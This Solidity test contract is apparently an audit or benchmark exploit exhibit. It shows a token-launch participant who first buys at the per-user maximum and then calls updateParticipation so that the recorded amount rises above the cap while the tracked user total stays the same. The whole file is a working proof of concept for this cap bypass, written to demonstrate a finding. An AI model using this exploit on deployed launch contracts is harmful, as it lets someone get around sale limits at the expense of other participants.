// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Types.sol";

contract Exploit_184_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        LaunchGroupSettings memory settings = _setupGroupAndPrice();

        address attacker = user1;
        bytes32 userId = bytes32("attackerUser");
        bytes32 prevId = bytes32("partMax");
        bytes32 newId = bytes32("partOverMax");

        _attacker(attacker);

        _participateAtMax(attacker, userId, prevId, settings.maxTokenAmountPerUser);

        uint256 overMaxAmount = settings.maxTokenAmountPerUser + 1e18 - 1;
        _updateTo(attacker, userId, prevId, newId, overMaxAmount);

        ParticipationInfo memory info = launch.getParticipationInfo(newId);
        assertGt(info.tokenAmount, settings.maxTokenAmountPerUser, "max token amount exceeded");
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, userId),
            settings.maxTokenAmountPerUser,
            "tracked user tokens did not increase"
        );
    }

    function _setupGroupAndPrice() private returns (LaunchGroupSettings memory settings) {
        settings = _setupLaunchGroup();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 1, isEnabled: true})
        );
    }

    function _participateAtMax(address attacker, bytes32 userId, bytes32 partId, uint256 amount) private {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));
        uint256 currencyAmount = _getCurrencyAmount(testLaunchGroupId, address(currency), amount);

        vm.startPrank(attacker);
        currency.approve(address(launch), currencyAmount);
        launch.participate(request, signature);
        vm.stopPrank();
    }

    function _updateTo(
        address attacker,
        bytes32 userId,
        bytes32 prevId,
        bytes32 newId,
        uint256 newTokenAmount
    ) private {
        UpdateParticipationRequest memory request = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.prank(attacker);
        launch.updateParticipation(request, signature);
    }
}
